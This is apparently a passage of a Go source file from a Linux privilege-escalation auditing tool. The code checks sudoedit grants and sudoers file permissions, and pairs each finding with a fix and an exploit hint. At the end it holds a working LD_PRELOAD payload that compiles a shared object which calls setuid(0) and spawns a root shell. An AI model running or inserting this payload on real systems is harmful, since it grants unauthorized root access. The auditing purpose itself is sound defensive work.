	"/root/",
}

// sudoeditCaps handles a "sudoedit <path>..." spec. Each path is a file the caller may
// edit as the victim; it is reported only when a path is sensitive for that victim, so a
// sudoedit grant on an ordinary application file stays unreported. Kind "file-write"
// makes the renderer rate it HIGH for a root victim and MEDIUM for another user.
func sudoeditCaps(t probe.Target, spec, victim string) []probe.Capability {
	fields := strings.Fields(spec)
	if len(fields) < 2 {
		return nil // a bare "sudoedit" with no file is rejected by sudo
	}
	var hits []string
	for _, p := range fields[1:] {
		if strings.HasPrefix(p, "-") {
			continue // an option, not a path
		}
		if sensitiveForVictim(t, p, victim) {
			hits = append(hits, p)
		}
	}
	if len(hits) == 0 {
		return nil
	}
	return []probe.Capability{{
		Kind: "file-write",
		Command: "sudoedit " + runAsFlag(victim) + strings.Join(hits, " ") +
			"   # edit access as " + victim + "; review whether this grant is needed",
	}}
}

// sensitiveForVictim reports whether editing p as victim is an escalation: for root (or
// an unspecified/ALL run-as), any file that controls what root runs or who authenticates;
// for another user, a file under that user's home (their login/shell files, SSH keys).
func sensitiveForVictim(t probe.Target, p, victim string) bool {
	if victim == "" || victim == "root" || victim == "ALL" {
		for _, s := range sensitiveEditTargets {
			if p == s || (strings.HasSuffix(s, "/") && strings.HasPrefix(p, s)) {
				return true
			}
		}
		return false
	}
	if a, ok := t.AccountByName(victim); ok && a.Home != "" {
		return strings.HasPrefix(p, a.Home+"/")
	}
	return false
}

func firstWord(s string) string {
	if i := strings.IndexByte(strings.TrimSpace(s), ' '); i >= 0 {
		return strings.TrimSpace(s)[:i]
	}
	return strings.TrimSpace(s)
}

func sudoersExposureFindings(t probe.Target) []probe.Finding {
	paths := []string{mainFile}
	for _, entry := range t.Entries(dropInDir) {
		if entry.IsDir() || ignored(entry.Name()) {
			continue
		}
		paths = append(paths, dropInDir+"/"+entry.Name())
	}

	var findings []probe.Finding
	for _, filePath := range paths {
		perm, ok, _ := t.StatFile(filePath)
		if !ok {
			continue
		}
		actor, exposed := sudoersReader(t, perm)
		if !exposed {
			continue
		}
		raw, err := t.Read(filePath)
		if err != nil || !hasActiveSudoersContent(raw) {
			continue
		}
		findings = append(findings, probe.Finding{
			Path:     filePath,
			Evidence: "is readable by " + actor + " (" + perm.ModeString() + " " + perm.OwnerString() + "), exposing sudoers policy",
			Actor:    actor,
			Gains:    "sudoers policy contents (allowed commands, run-as accounts and NOPASSWD rules)",
			Effect:   "read sudoers policy rules directly without authenticating to sudo",
			Command:  "chmod 0440 " + filePath + " && chown root:root " + filePath,
			Exploit:  "cat " + filePath + "   # read the sudoers policy directly without authenticating to sudo",
			Sev:      probe.SevLow,
		})
	}
	return findings
}

func sudoersReader(t probe.Target, perm probe.Permission) (string, bool) {
	var a probe.Audience
	if perm.Mode&0o004 != 0 {
		a.World = true
	} else if perm.Mode&0o040 != 0 && perm.GID != 0 && perm.Group != "root" {
		// Same rule as T-09: report group exposure only when membership is
		// confirmed to include a non-root account (unknown membership is not a finding).
		if confers, known := t.GroupConfersAccess(perm.Group, "root"); known && confers {
			a.Group = perm.GroupNameOrDefault()
		}
	}
	if !a.World && a.Group == "" && perm.UID != 0 && perm.Owner != "" && perm.Owner != "root" {
		a.Owner = perm.Owner
	}
	// Reading needs search permission on every directory on the way: a 0644
	// drop-in inside RHEL's 0750 root:root /etc/sudoers.d is not readable by users.
	r, ok := t.Reach(perm.Path, a, "root")
	if !ok {
		return "", false
	}
	return r.Scope, true
}

func dedupeAndSort(findings []probe.Finding) []probe.Finding {
	seen := map[string]bool{}
	var out []probe.Finding
	for _, f := range findings {
		key := f.Path + "\x00" + f.Actor + "\x00" + f.Gains + "\x00" + f.Evidence
		if seen[key] {
			continue
		}
		seen[key] = true
		out = append(out, f)
	}
	sort.Slice(out, func(i, j int) bool {
		if out[i].Gains != out[j].Gains {
			return out[i].Gains < out[j].Gains
		}
		if out[i].Path != out[j].Path {
			return out[i].Path < out[j].Path
		}
		return out[i].Evidence < out[j].Evidence
	})
	return out
}

// preloadHook builds the shared object used in the LD_PRELOAD break-out.
const preloadHook = `printf '#include <stdlib.h>\n__attribute__((constructor)) void x(){setuid(0);system("/bin/sh");}' >/tmp/h.c && gcc -shared -fPIC -o /tmp/hook.so /tmp/h.c`
